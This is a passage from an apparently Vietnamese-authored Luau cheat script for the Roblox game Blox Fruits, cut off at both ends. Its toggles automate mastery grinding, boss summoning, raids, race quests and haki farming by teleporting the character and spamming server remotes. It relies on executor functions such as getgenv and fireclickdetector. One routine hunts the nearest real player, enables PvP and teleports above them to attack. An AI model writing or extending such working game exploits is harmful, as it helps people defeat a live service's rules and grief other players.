								task.wait(0.15)
							end
						else
							v45 = tick()
							v44 = false
						end
					end
				end)
			end
		end)
		Players:AddSection("Miscellanea / Mastery")
		Players:AddSlider({
			Name = "Choose Health Percent",
			Description = "Chọn % máu để bắt đầu dùng skill",
			Min = 10,
			Max = 100,
			Default = 30,
			Flag = "mastery_health_percent",
			Callback = function(masteryHealthPercent)
				_G.MasteryHealthPercent = masteryHealthPercent
			end,
		})
		Players:AddToggle({
			Name = "Auto Mastery Fruits",
			Description = "Cày thông thạo trái",
			Default = false,
			Flag = "auto_mastery_fruits",
			Callback = function(farmMastery_Dev, p)
				_G.FarmMastery_Dev = farmMastery_Dev
				v195(farmMastery_Dev, p)
			end,
		})
		Players:AddToggle({
			Name = "Auto Mastery Gun",
			Description = "Cày thông thạo súng",
			Default = false,
			Flag = "FarmMastery_G",
			Callback = function(farmMastery_G, p)
				_G.FarmMastery_G = farmMastery_G
				v195(farmMastery_G, p)
			end,
		})
		Players:AddSlider({
			Name = "Sword Mastery Target",
			Min = 1,
			Max = 600,
			Default = 600,
			Flag = "SwordMasteryTarget",
		})
		Players:AddToggle({
			Name = "Auto Mastery All Sword",
			Description = "Cày thông thạo tất cả kiểm",
			Default = false,
			Flag = "MasterySword",
			Callback = function(farmMastery_S, p)
				_G.FarmMastery_S = farmMastery_S
				v195(farmMastery_S, p)
			end,
		})
		callback3:AddSection("Generals Quests / Items")

		if World3 then
			callback3:AddToggle({
				FarmFlags = { "AutoUnHaki" },
				Name = "Auto Unlocked Puzzle",
				Description = "Tự động mở haki màu trên pháo đài",
				Default = false,
				Flag = "AutoUnlockedPuzzle",
				Callback = function(autoUnHaki)
					_G.AutoUnHaki = autoUnHaki
				end,
			})
			local v196 = require(replicated.Economy.ItemId)
			local rfModificationFunction = replicated.Modules.Net["RF/ModificationFunction"]

			local function v198(p)
				rfModificationFunction:InvokeServer({
					Type = "SetEquip",
					IsEquipped = true,
					ItemId = v196.getId(p, "Skin"):unwrap(),
				})
			end

			local v199 = {}
			v199["Really red"] = "Pure Red"
			v199.Oyster = "Snow White"
			v199["Hot pink"] = "Winter Sky"
			local v200 = CFrame.new(-5077.81, 314.8, -2982.93)
			task.spawn(function()
				while task.wait(Sec) do
					if not _G.AutoUnHaki then
						continue
					end

					_tp(v200)
					task.wait(2)
					pcall(function()
						local boatCastle = workspace.Map:FindFirstChild("Boat Castle")
						local circle = boatCastle
							and boatCastle:FindFirstChild("Summoner")
							and boatCastle.Summoner:FindFirstChild("Circle")

						if not circle then
							return
						end

						for _, child in pairs(circle:GetChildren()) do
							if child.Name ~= "Part" then
								continue
							end

							local part = child:FindFirstChild("Part")

							if not (not (part and part.BrickColor) or tostring(part.BrickColor) ~= "Lime green") then
								continue
							end

							local v44 = v199[tostring(child.BrickColor)]

							if not (v44 and GetIn(v44)) then
								continue
							end

							v198(v44)

							repeat
								task.wait()
								_tp(child.CFrame)
								local autoUnHaki = _G.AutoUnHaki
								local v45

								if autoUnHaki then
									v45 = part and tostring(part.BrickColor) == "Lime green"
								else
									v45 = not autoUnHaki
								end
							until v45
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoSpawnRipIndra", "AutoUnHaki" },
				Name = "Auto Spawn Rip Indra",
				Description = "Tự mở Haki màu và dùng God's Chalice gọi Rip Indra",
				Default = false,
				Flag = "AutoSpawnRipIndra",
				Callback = function(autoSpawnRipIndra)
					_G.AutoSpawnRipIndra = autoSpawnRipIndra

					if not autoSpawnRipIndra then
						_G.AutoUnHaki = false
					end
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.AutoSpawnRipIndra then
						pcall(function()
							if GetConnectionEnemies("rip_indra True Form") then
								_G.AutoSpawnRipIndra = false
								_G.AutoUnHaki = false
							elseif GetBP("God's Chalice") then
								local boatCastle = workspace.Map:FindFirstChild("Boat Castle")
								local circle = boatCastle
									and boatCastle:FindFirstChild("Summoner")
									and boatCastle.Summoner:FindFirstChild("Circle")

								if not circle then
									return
								end

								for _, child in pairs(circle:GetChildren()) do
									local v44 = child.Name == "Part"

									if v44 then
										v44 = v199[tostring(child.BrickColor)]
									end

									if not v44 then
										continue
									end

									local part = child:FindFirstChild("Part")

									if not part or tostring(part.BrickColor) ~= "Lime green" then
										_G.AutoUnHaki = true
										return
									end
								end

								_G.AutoUnHaki = false
								EquipWeapon("God's Chalice")
								_tp(CFrame.new(-5561.06738, 314.375793, -2663.88892))
							else
								_G.AutoUnHaki = false
							end
						end)
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoHytHallow" },
				Name = "Auto Soul Reaper [Fully]",
				Description = "Tự động farm Soul Reaper",
				Default = false,
				Flag = "AutoSoulReaper",
				Callback = function(autoHytHallow)
					_G.AutoHytHallow = autoHytHallow
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.AutoHytHallow then
						pcall(function()
							local v44 = GetConnectionEnemies("Soul Reaper")

							if v44 and v44:FindFirstChild("Humanoid") and v44.Humanoid.Health > 0 then
								repeat
									task.wait()
									v6.Kill(v44, _G.AutoHytHallow)
									BringEnemy()
								until v44.Humanoid.Health <= 0 or not _G.AutoHytHallow
							elseif GetBP("Hallow Essence") then
								Vector3.new(-4573349 / 512, 146.83154296875, 6062.55078125)
								_tp(CFrame.new((Vector3.new(-4573349 / 512, 146.83154296875, 6062.55078125))))

								while true do
									task.wait(Sec)
									_tp(CFrame.new((Vector3.new(-4573349 / 512, 146.83154296875, 6062.55078125))))

									if
										plr.Character
										and plr.Character:FindFirstChild("HumanoidRootPart")
										and (plr.Character.HumanoidRootPart.Position - Vector3.new(-4573349 / 512, 146.83154296875, 6062.55078125)).Magnitude < 10
									then
										break
									end

									if not _G.AutoHytHallow then
										EquipWeapon("Hallow Essence")
										return
									end
								end

								EquipWeapon("Hallow Essence")
							elseif not replicated.Remotes.CommF_:InvokeServer("Bones", "Buy", 1, 1) then
								task.wait(2)
							end
						end)
					end
				end
			end)
			callback3:AddToggle({
				Name = "Auto Random Bones",
				Description = "Quay Xương",
				Default = false,
				Flag = "AutoRandomBones",
				Callback = function(auto_Random_Bone)
					_G.Auto_Random_Bone = auto_Random_Bone
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if _G.Auto_Random_Bone then
							repeat
								task.wait()
								replicated.Remotes.CommF_:InvokeServer("Bones", "Buy", 1, 1)
							until not _G.Auto_Random_Bone
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "TryLucky" },
				Name = "Auto Try Luck Gravestone",
				Description = "Lọ Để Thử Vận May",
				Default = false,
				Flag = "AutoTryLuck",
				Callback = function(tryLucky)
					_G.TryLucky = tryLucky
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if not _G.TryLucky then
						continue
					end

					local cframe = CFrame.new(-8761.3154296875, 164.85829162598, 6161.1567382813)

					if plr.Character.HumanoidRootPart.CFrame == cframe then
						if plr.Character.HumanoidRootPart.CFrame == cframe then
							replicated.Remotes.CommF_:InvokeServer("gravestoneEvent", 1)
						end
					else
						_tp(CFrame.new(-8761.3154296875, 164.85829162598, 6161.1567382813))
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "Praying" },
				Name = "Auto Pray Gravestone",
				Description = "Cầu Nguyện Hòn Đá (Bú Cần)",
				Default = false,
				Flag = "AutoPrayGravestone",
				Callback = function(praying)
					_G.Praying = praying
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if not _G.Praying then
						continue
					end

					local cframe = CFrame.new(-8761.3154296875, 164.85829162598, 6161.1567382813)

					if plr.Character.HumanoidRootPart.CFrame == cframe then
						if plr.Character.HumanoidRootPart.CFrame == cframe then
							replicated.Remotes.CommF_:InvokeServer("gravestoneEvent", 2)
						end
					else
						_tp(CFrame.new(-8761.3154296875, 164.85829162598, 6161.1567382813))
					end
				end
			end)
			v2 = _G
			v2.Dough_LoopID = (v2.Dough_LoopID or 0) + 1
			local dough_LoopID = _G.Dough_LoopID
			v2 = { "Cookie Crafter", "Cake Guard", "Baking Staff", "Head Baker" }
			CFrame.new(-2091.911865234375, 70.00884246826172, -12142.8359375)
			callback3:AddToggle({
				FarmFlags = { "Doughv2", "FarmEliteHunt" },
				Name = "Auto Dough King Fully",
				Description = "Tự động Triệu Hồi Dough King",
				Default = false,
				Flag = "AutoUnlockDoughDungeon",
				Callback = function(doughv, p)
					_G.Doughv2 = doughv

					if not (doughv or p) then
						_G.FarmEliteHunt = false
					end
				end,
			})
			task.spawn(function()
				while task.wait(Sec or 0.3) do
					if dough_LoopID ~= _G.Dough_LoopID then
						return
					end

					if _G.Doughv2 and World3 then
						pcall(function()
							local _localPlayer = game.Players.LocalPlayer
						end)
					elseif not World3 then
						_G.FarmEliteHunt = false
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoPhoenixF" },
				Name = "Auto Unlock Phoenix Dungeon",
				Description = "Mở raid Phonenix",
				Default = false,
				Flag = "AutoPhoenixDungeon",
				Callback = function(autoPhoenixF)
					_G.AutoPhoenixF = autoPhoenixF
				end,
			})
			task.spawn(function()
				while task.wait(0.1) do
					if _G.AutoPhoenixF then
						pcall(function()
							if not GetBP("Bird-Bird: Phoenix") then
								return
							end

							if plr.Backpack:FindFirstChild(plr.Data.DevilFruit.Value) then
								if not (plr.Backpack:FindFirstChild(plr.Data.DevilFruit.Value).Level.Value >= 400) then
									return
								end
							else
								if not plr.Character:FindFirstChild(plr.Data.DevilFruit.Value) then
									return
								end

								if not (plr.Character:FindFirstChild(plr.Data.DevilFruit.Value).Level.Value >= 400) then
									return
								end
							end

							_tp(CFrame.new(-2812.76708984375, 254.803466796875, -6448927 / 512))

							if not ((CFrame.new(-2812.76708984375, 254.803466796875, -6448927 / 512).Position - plr.Character.HumanoidRootPart.Position).Magnitude <= 10) then
								return
							end

							replicated.Remotes.CommF_:InvokeServer("SickScientist", "Check")
							replicated.Remotes.CommF_:InvokeServer("SickScientist", "Heal")
						end)
					end
				end
			end)
		end

		local v202 = false
		local v203 = false
		local v204 = false
		local v205 = false
		local v206 = 0
		local v207 = 0
		local v208

		if World2 then
			local v209 = workspace.Map.CircleIsland.RaidSummon.Button.Main:WaitForChild("ClickDetector")
			task.spawn(function()
				while task.wait(0.5) do
					if _G.AutoCyborg then
						pcall(function()
							local character = plr.Character
							local humanoid = character and character:FindFirstChild("Humanoid")

							if not humanoid then
								return
							end

							if humanoid.Health <= 0 then
								return
							end

							local v48 = tonumber(tostring(replicated.Remotes.CommF_:InvokeServer(
								"CyborgTrainer",
								"Check"
							)))

							if tostring(plr.Data.Race.Value) == "Cyborg" then
								_G.AutoCyborg = false
								_G.AutoCyborgChest = false
								v204 = false
								v208:Set(false)
							elseif v48 == 2 then
								_G.AutoCyborg = false
								_G.AutoCyborgChest = false
								v204 = false
								v208:Set(false)
							else
								local v49 = replicated.Remotes.CommF_:InvokeServer("CheckBlockPart")

								if v48 == 1 or v49 then
									_G.AutoCyborgChest = false
									v204 = false

									if not (plr.Data.Fragments.Value >= 2500) then
										return
									end

									if not (tick() - v207 >= 5) then
										return
									end

									v207 = tick()
									replicated.Remotes.CommF_:InvokeServer("CyborgTrainer", "Buy")
								elseif GetBP("Core Brain") then
									_G.AutoCyborgChest = false
									v204 = false
									humanoid:UnequipTools()
									task.wait(0.3)
									fireclickdetector(v209)
									task.wait(1)
								else
									local v50 = GetBP("Fist of Darkness")

									if v203 or not v50 then
										if v203 then
											if v202 then
												_G.AutoCyborgChest = false
												v204 = true
											else
												v204 = false

												if v50 then
													_G.AutoCyborgChest = false
													humanoid:EquipTool(v50)
													task.wait(0.3)
													fireclickdetector(v209)
													task.wait(1)
													v202 = not GetBP("Fist of Darkness")
													v203 = v202
												else
													_G.AutoCyborgChest = true
												end
											end
										else
											_G.AutoCyborgChest = false
											v204 = false
											humanoid:UnequipTools()
											task.wait(0.2)
											local v51 = ""
											local eventConnection = getgenv().RealKidRawNotice.Event:Connect(function(value)
												local v52 = string.lower(value)

												if v51 ~= "" then
													return
												end

												if
													not v52:find("core brain", 1, true)
													and not v52:find("microchip", 1, true)
												then
													return
												end

												v51 = v52
											end)
											fireclickdetector(v209)
											task.wait(2)
											eventConnection:Disconnect()

											if string.find(v51, "core brain", 1, true) then
												v202 = true
											else
												if not string.find(v51, "microchip", 1, true) then
													return
												end

												v202 = false
											end

											v203 = true
										end
									else
										_G.AutoCyborgChest = false
										v204 = false
										humanoid:EquipTool(v50)
										task.wait(0.3)
										fireclickdetector(v209)
										task.wait(1)
										v202 = not GetBP("Fist of Darkness")
										v203 = v202
									end
								end
							end
						end)
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoRaidLaw" },
				Name = "Auto Raid Law (Order)",
				Description = "Tự động đánh Order",
				Default = false,
				Flag = "auto_raid_law",
				Callback = function(autoRaidLaw)
					_G.AutoRaidLaw = autoRaidLaw
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.AutoRaidLaw or v204 then
						pcall(function()
							local v48 = GetConnectionEnemies("Order")

							if v48 and v48:FindFirstChild("Humanoid") and v48.Humanoid.Health > 0 then
								while true do
									task.wait()
									local autoRaidLaw = _G.AutoRaidLaw or v204

									if not autoRaidLaw then
										break
									end

									v6.Kill(v48, autoRaidLaw)
									BringEnemy()

									if not v48.Parent then
										return
									end

									if v48.Humanoid.Health <= 0 then
										return
									end
								end
							else
								if _G.AutoCyborg and GetBP("Core Brain") then
									return
								end

								if GetBP("Microchip") then
									if not (tick() - v206 >= 10) then
										return
									end

									fireclickdetector(v209)
									v206 = tick()
								else
									if not (tick() - v206 >= 15) then
										return
									end

									if not v205 then
										if not (plr.Data.Fragments.Value >= 1000) then
											return
										end

										v205 = true
										replicated.Remotes.CommF_:InvokeServer("BlackbeardReward", "Microchip", "2")
										v206 = 0
										v205 = false
									end
								end
							end
						end)
					end
				end
			end)
			local v210 = {}
			local v211 = {}
			local v212 = 0

			local function v213()
				local v49 = GetInventoryByType("Blox Fruit")
				local v50 = {}

				for _, v51 in pairs(type(v49) == "table" and v49 or {}) do
					local price = type(v51) == "table" and tonumber(v51.Price or v51.Value)

					if not (type(v51) == "table" and v51.Type == "Blox Fruit" and v51.Name and price) then
						continue
					end

					if not (price > 0 and price < 1000000) then
						continue
					end

					table.insert(v50, { Name = v51.Name, Value = price })
				end

				table.sort(v50, function(a, b): boolean
					if a.Value ~= b.Value then
						return a.Value < b.Value
					end

					return a.Name < b.Name
				end)
				return v50[1]
			end

			local function v214(player)
				if not player then
					return false
				end

				if player ~= plr and not v210[player.UserId] and player:GetAttribute("PvpDisabled") ~= true then
					local v49 = v211[player.UserId]

					if not (v49 and tick() - v49 < 15) then
						local character = player.Character
						local humanoid = character and character:FindFirstChildOfClass("Humanoid")
						local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

						if not humanoid then
							return false
						end

						if not (humanoid.Health <= 0) and humanoidRootPart then
							local safeZones = workspace:FindFirstChild("_WorldOrigin")
								and workspace._WorldOrigin:FindFirstChild("SafeZones")

							if safeZones and humanoid.Health / humanoid.MaxHealth >= 0.9 then
								for _, part in ipairs(safeZones:GetChildren()) do
									if
										part:IsA("BasePart")
										and (part.Position - humanoidRootPart.Position).Magnitude <= 400
									then
										return false
									end
								end
							end

							local team = tostring(plr.Team)
							local team2 = tostring(player.Team)
							local selected = team2 ~= team

							if not selected then
								local selected2 = team == "Pirates"

								if not selected2 then
									return selected2
								end

								return team2 == "Pirates"
							end

							return selected
						end
					end
				end

				return false
			end

			local function v215()
				local humanoidRootPart = plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")

				if not humanoidRootPart then
					return nil
				end

				local v49 = 1e999
				local v50
				local ipairs = ipairs
				local Players2 = game:GetService("Players")

				for _, player in ipairs(Players2:GetPlayers()) do
					if not v214(player) then
						continue
					end

					local magnitude = (player.Character.HumanoidRootPart.Position - humanoidRootPart.Position).Magnitude

					if not (magnitude < v49) then
						continue
					end

					v50 = player
					v49 = magnitude
				end

				return v50
			end

			local v216 = {}
			v216.Ghoul = {
				alchemistTarget = -2,
				wenlock1 = function()
					local pvpDisabled = plr.PlayerGui:FindFirstChild("Main")
						and plr.PlayerGui.Main:FindFirstChild("PvpDisabled", true)

					if pvpDisabled and pvpDisabled.Visible then
						replicated.Remotes.CommF_:InvokeServer("EnablePvp")
						task.wait(1)
					end

					local v50 = v215()

					if v50 then
						local character = v50.Character
						local humanoid = character and character:FindFirstChildOfClass("Humanoid")

						if not humanoid then
							return
						end

						local lastTime = tick()
						local lastTime2 = 0
						local v51 = true
						local heartbeatConnection
						heartbeatConnection = RunSer.Heartbeat:Connect(function()
							if not (_G.Auto_RaceV3 and v50.Parent) then
								heartbeatConnection:Disconnect()
							elseif not character.Parent then
								heartbeatConnection:Disconnect()
							elseif humanoid.Health <= 0 then
								heartbeatConnection:Disconnect()
							elseif not v51 then
								heartbeatConnection:Disconnect()
							elseif tick() - lastTime >= 30 then
								heartbeatConnection:Disconnect()
							else
								local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")

								if humanoidRootPart then
									local cframe = CFrame.new(humanoidRootPart.Position)
									local getgenv = getgenv()
									getgenv.Mousepos = cframe
									_tp(humanoidRootPart.CFrame * CFrame.new(0, 30, 0))
								end
							end
						end)

						repeat
							task.wait(0.1)
							local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")

							if humanoidRootPart then
								local v52 = v15()

								if v52 and (v52.Position - humanoidRootPart.Position).Magnitude <= 300 then
									UseGlobalSkills()
								end
							end

							if tick() - lastTime2 >= 2 then
								lastTime2 = tick()
								v51 = replicated.Remotes.CommF_:InvokeServer("Wenlocktoad", "1") == 1
							end
						until
							not (_G.Auto_RaceV3 and v50.Parent and character.Parent)
							or humanoid.Health <= 0
							or not v51
							or tick() - lastTime >= 30

						heartbeatConnection:Disconnect()

						if humanoid.Health <= 0 then
							local userId = v50.UserId
							v210[userId] = true
							local userId2 = v50.UserId
							v211[userId2] = nil
						else
							if not v51 then
								return
							end

							if not (tick() - lastTime >= 30) then
								return
							end

							local userId = v50.UserId
							v211[userId] = tick()
						end
					end
				end,
			}
			v216.Cyborg = {
				alchemistTarget = -2,
				wenlock1 = function()
					if not (tick() - v212 >= 3) then
						return
					end

					local v50 = v213()

					if not v50 then
						return
					end

					v212 = tick()
					replicated.Remotes.CommF_:InvokeServer("LoadFruit", v50.Name)
					task.wait(0.5)
					local child = plr.Backpack:FindFirstChild(v50.Name)

					if not child then
						return
					end

					local humanoid = plr.Character and plr.Character:FindFirstChildOfClass("Humanoid")

					if humanoid then
						humanoid:EquipTool(child)
					end

					replicated.Remotes.CommF_:InvokeServer("Wenlocktoad", "1")
				end,
			}
			v216.Mink = {
				alchemistTarget = -2,
				wenlock1 = function()
					if not _G.AutoFarmChest then
						_G.AutoFarmChest = true
					end
				end,
				wenlock1Fail = function()
					_G.AutoFarmChest = false
				end,
			}
			v216.Human = {
				alchemistTarget = -2,
				wenlock1 = function()
					local v50 = {
						{
							name = "Orbitus",
							pos = CFrame.new(-2172.73, 103.32, -4015.02),
						},
						{
							name = "Jeremy",
							pos = CFrame.new(2006.92, 448.95, 853.98),
						},
						{
							name = "Diamond",
							pos = CFrame.new(-1576.71, 198.59, 13.72),
						},
					}

					for _, v51 in ipairs(v50) do
						if not _G.Auto_RaceV3 then
							return
						end

						local v52 = GetConnectionEnemies(v51.name)

						if v52 then
							repeat
								task.wait()
								v6.Kill(v52, _G.Auto_RaceV3)
								BringEnemy()
								local parent = v52.Parent
								local v53 = if parent then v52.Humanoid.Health <= 0 else not parent
							until v53 or not _G.Auto_RaceV3
						else
							_tp(v51.pos)
						end
					end
				end,
			}
			v216.Skypiea = {
				alchemistTarget = -2,
				wenlock1 = function()
					for _, child in pairs(game.Players:GetChildren()) do
						if not (child.Name ~= plr.Name and child:FindFirstChild("Data") and tostring(child.Data.Race.Value) == "Skypiea" and child.Character) then
							continue
						end

						if not child.Character:FindFirstChild("HumanoidRootPart") then
							continue
						end

						repeat
							task.wait()
							_tp(child.Character.HumanoidRootPart.CFrame * CFrame.new(0, 8, 0))
						until not child.Character or child.Character.Humanoid.Health <= 0 or not _G.Auto_RaceV3
					end
				end,
			}
			v216.Fishman = {
				alchemistTarget = -2,
				wenlock1 = function()
					if not _G.SeaBeast1 then
						_G.SeaBeast1 = true
						_G.SailBoats = true
					end
				end,
				wenlock1Fail = function()
					_G.SeaBeast1 = false
					_G.SailBoats = false
				end,
			}

			local function v217()
				return replicated.Remotes.CommF_:InvokeServer("Alchemist", "1")
			end

			task.spawn(function()
				while task.wait(1) do
					if _G.Auto_RaceV3 then
						pcall(function()
							if not v216[tostring(plr.Data.Race.Value)] then
								return
							end

							if replicated.Remotes.CommF_:InvokeServer("BartiloQuestProgress", "Bartilo") ~= 3 then
								return
							end

							v217()
						end)
					end
				end
			end)
		end

		callback3:AddSection("Buso/Aura Colours")
		callback3:AddToggle({
			FarmFlags = { "Tp_MasterA" },
			Name = "Auto Teleport Barista Cousin",
			Description = "Teleport Barista Cousin",
			Default = false,
			Flag = "AutoTeleportBarista",
			Callback = function(tp_MasterA)
				_G.Tp_MasterA = tp_MasterA
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				if _G.Tp_MasterA then
					pcall(function()
						for _, child in pairs(replicated.NPCs:GetChildren()) do
							if child.Name == "Barista Cousin" then
								_tp(child.HumanoidRootPart.CFrame)
							end
						end
					end)
				end
			end
		end)
		callback3:AddButton({
			Name = "Buy Buso Haki Recipes",
			Description = "Mua haki màu từ Barista Cousin",
			Callback = function()
				replicated.Remotes.CommF_:InvokeServer("ColorsDealer", "2")
			end,
		})
		callback3:AddToggle({
			Name = "Auto Buy Haki Recipes",
			Description = "Tự mua công thức haki từ Barista Cousin",
			Default = false,
			Flag = "AutoBuyHakiRecipes",
			Callback = function(autoBuyHakiRecipes)
				_G.AutoBuyHakiRecipes = autoBuyHakiRecipes
			end,
		})
		task.spawn(function()
			while task.wait(3) do
				if _G.AutoBuyHakiRecipes then
					pcall(function()
						replicated.Remotes.CommF_:InvokeServer("ColorsDealer", "2")
					end)
				end
			end
		end)
		Players:AddSection("Instinct / Observation")
		local v218 = Players:AddParagraph("Observation", "Điểm né hiện tại: Đang tải...")
		task.spawn(function()
			while task.wait(3) do
				pcall(function()
					local v49 = replicated.Remotes.CommF_:InvokeServer("KenTalk", "Status")
					local v50 = v49 and tonumber(string.match(tostring(v49), "%d+"))
					local setDesc = v218.SetDesc
					local v51 = v218

					if v50 then
						setDesc(v51, "Điểm né hiện tại: " .. v50)
					else
						setDesc(v51, "Điểm né hiện tại: " .. "Không có dữ liệu")
					end
				end)
			end
		end)
		Players:AddToggle({
			FarmFlags = { "obsFarm" },
			Name = "Auto Farm Observation",
			Description = "Tự động farm haki quan sát",
			Default = false,
			Flag = "AutoFarmObservation",
			Callback = function(obsFarm)
				_G.obsFarm = obsFarm
			end,
		})
		task.spawn(function()
			while task.wait(0.2) do
				pcall(function()
					if not _G.obsFarm then
						return
					end

					replicated.Remotes.CommE:FireServer("Ken", true)
					local kenDodgesLeft = plr:GetAttribute("KenDodgesLeft")

					if kenDodgesLeft == 0 then
						local v49 = kenDodgesLeft // 2
						bit32.band(v49, 16383)
						KenTest = false
						local __g = _G
					else
						if not (plr:GetAttribute("KenDodgesLeft") > 0) then
							return
						end

						replicated.Remotes.CommE:FireServer("Ken", true)
						KenTest = true
					end
				end)
			end
		end)
		task.spawn(function()
			while task.wait(0.2) do
				pcall(function()
					if not _G.obsFarm then
						return
					end

					if World1 then
						if not workspace.Enemies:FindFirstChild("Galley Captain") then
							_tp(CFrame.new(5533.29785, 88.1079102, 4852.3916))
						elseif KenTest then
							repeat
								task.wait()
								_tp(workspace.Enemies:FindFirstChild("Galley Captain").HumanoidRootPart.CFrame * CFrame.new(3, 0, 0))
							until _G.obsFarm == false or KenTest == false
						else
							repeat
								task.wait()
								_tp(workspace.Enemies:FindFirstChild("Galley Captain").HumanoidRootPart.CFrame * CFrame.new(0, 50, 0))
							until _G.obsFarm == false or KenTest
						end
					elseif World2 then
						if not workspace.Enemies:FindFirstChild("Lava Pirate") then
							_tp(CFrame.new(-5478.39209, 15.9775667, -5246.9126))
						elseif KenTest then
							repeat
								task.wait()
								_tp(workspace.Enemies:FindFirstChild("Lava Pirate").HumanoidRootPart.CFrame * CFrame.new(3, 0, 0))
							until _G.obsFarm == false or KenTest == false
						else
							repeat
								task.wait()
								_tp(workspace.Enemies:FindFirstChild("Lava Pirate").HumanoidRootPart.CFrame * CFrame.new(0, 50, 0))
							until _G.obsFarm == false or KenTest
						end
					else
						if not World3 then
							return
						end

						if not workspace.Enemies:FindFirstChild("Venomous Assailant") then
							_tp(CFrame.new(4501.87, 1232.24, 352.9))
						elseif KenTest then
							repeat
								task.wait()
								_tp(workspace.Enemies:FindFirstChild("Venomous Assailant").HumanoidRootPart.CFrame * CFrame.new(3, 0, 0))
							until _G.obsFarm == false or KenTest == false
						else
							repeat
								task.wait()
								_tp(workspace.Enemies:FindFirstChild("Venomous Assailant").HumanoidRootPart.CFrame * CFrame.new(0, 50, 0))
							until _G.obsFarm == false or KenTest
						end
					end
				end)
			end
		end)
		Players:AddToggle({
			FarmFlags = { "hopfarmken" },
			Name = "Auto Farm Observation Hop",
			Description = "Tự động chuyển server khi hết đòn né",
			Default = false,
			Flag = "AutoFarmObservationHop",
			Callback = function(hopfarmken)
				_G.hopfarmken = hopfarmken
			end,
		})
		callback3:AddSection("Haki Quests")
		callback3:AddToggle({
			FarmFlags = { "AutoKenVTWO" },
			Name = "Auto Observation V2",
			Description = "Tự động farm haki quan sát (V2)",
			Default = false,
			Flag = "AutoObservationV2",
			Callback = function(autoKenVTWO)
				_G.AutoKenVTWO = autoKenVTWO
			end,
		})
		task.spawn(function()
			local commF_ = replicated.Remotes.CommF_
			local cframe = CFrame.new(-12444.785, 332.403, -7673.18)
			CFrame.new(-12513.5195, 340.1137, -9873.0488)
			local cframe2 = CFrame.new(-10920.125, 624.202, -10266.995)
			local newCFrame = CFrame.new
			local v49 = table.pack(newCFrame(-12513.519, 340.113, -9873.048))
			local v50 = { "Apple" }
			table.move(v49, 1, v49.n, 2, v50)
			local newCFrame2 = CFrame.new
			local v51 = table.pack(newCFrame2(2286.007, 73.133, -7159.809))
			local v52 = { "Banana" }
			table.move(v51, 1, v51.n, 2, v52)
			local newCFrame3 = CFrame.new
			local v53 = table.pack(newCFrame3(-712.827, 98.577, 5711.954))
			local v54 = { "Pineapple" }
			table.move(v53, 1, v53.n, 2, v54)
			v50 = { v50, v52, v54 }

			local function fn(input, cframe3): boolean
				if not ((input.Position - cframe3.Position).Magnitude <= 10) then
					_tp(cframe3)
					return false
				end

				return true
			end

			local function fn2(humanoidRootPart, p)
				local v55 = p and "Captain Elephant" or "Forest Pirate"

				if v12() then
					if v13(v55, not p and "CitizenQuest" or nil, p and 1 or 50) then
						local v56 = GetConnectionEnemies(p and "Captain Elephant" or "Forest Pirate")

						if v56 then
							while true do
								task.wait()
								v6.Kill(v56, _G.AutoKenVTWO)
								BringEnemy()

								if not _G.AutoKenVTWO then
									break
								end

								if not v56.Parent then
									return
								end

								if not v56:FindFirstChild("Humanoid") then
									return
								end

								if v56.Humanoid.Health <= 0 then
									return
								end

								if not v12() then
									return
								end
							end
						else
							local _tp = _tp

							if not p then
								_tp((CFrame.new(-13277.568, 370.341, -7821.157)))
								return
							end

							local cframe3 = CFrame.new(-13493.128, 318.895, -8373.791)

							if cframe3 then
								_tp(cframe3)
							else
								_tp((CFrame.new(-13277.568, 370.341, -7821.157)))
							end
						end
					else
						commF_:InvokeServer("AbandonQuest")
						task.wait(0.5)
					end
				else
					if not fn(humanoidRootPart, cframe) then
						return
					end

					if p then
						commF_:InvokeServer("CitizenQuestProgress", "Citizen")
					else
						commF_:InvokeServer("StartQuest", "CitizenQuest", 1)
					end

					task.wait(0.5)
				end
			end

			while task.wait(Sec) do
				if _G.AutoKenVTWO then
					pcall(function()
						local character = plr.Character
						local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")
						local level = plr:FindFirstChild("Data") and plr.Data:FindFirstChild("Level")

						if not (World3 and humanoidRootPart and level) then
							return
						end

						if level.Value < 1800 then
							return
						end

						local v55 = commF_:InvokeServer("CitizenQuestProgress")

						if type(v55) ~= "table" then
							return
						end

						if v55.KilledBandits ~= true then
							fn2(humanoidRootPart, false)
						elseif v55.KilledBoss ~= true then
							fn2(humanoidRootPart, true)
						elseif GetBP("Fruit Bowl") then
							local beli = plr.Data:FindFirstChild("Beli")
							local v56 = commF_:InvokeServer("KenTalk", "Status")
							local v57 = tonumber((tostring(v56):gsub("%D", "")))

							if not beli then
								return
							end

							if beli.Value < 5000000 or not v57 then
								return
							end

							if v57 < 5000 then
								return
							end

							if not fn(humanoidRootPart, cframe2) then
								return
							end

							commF_:InvokeServer("KenTalk2", "Start")
							task.wait(0.5)
							commF_:InvokeServer("KenTalk2", "Buy")
							task.wait(1)

							if not GetBP("Fruit Bowl") then
								_G.AutoKenVTWO = false
							end
						else
							local v56 = commF_:InvokeServer("CitizenQuestProgress", "Citizen")

							if v56 ~= 2 then
								if v56 == 3 then
									GetBP("Apple")
								else
									if not fn(humanoidRootPart, cframe) then
										return
									end

									commF_:InvokeServer("CitizenQuestProgress", "Citizen")
									task.wait(0.5)
								end
							end
						end
					end)
				end
			end
		end)

		if World3 then
			callback3:AddToggle({
				FarmFlags = { "Auto_Rainbow_Haki" },
				Name = "Auto Rainbow Colors",
				Description = "Tự động farm Rainbow Colors",
				Default = false,
				Flag = "AutoRainbowColors",
				Callback = function(auto_Rainbow_Haki)
					_G.Auto_Rainbow_Haki = auto_Rainbow_Haki
				end,
			})
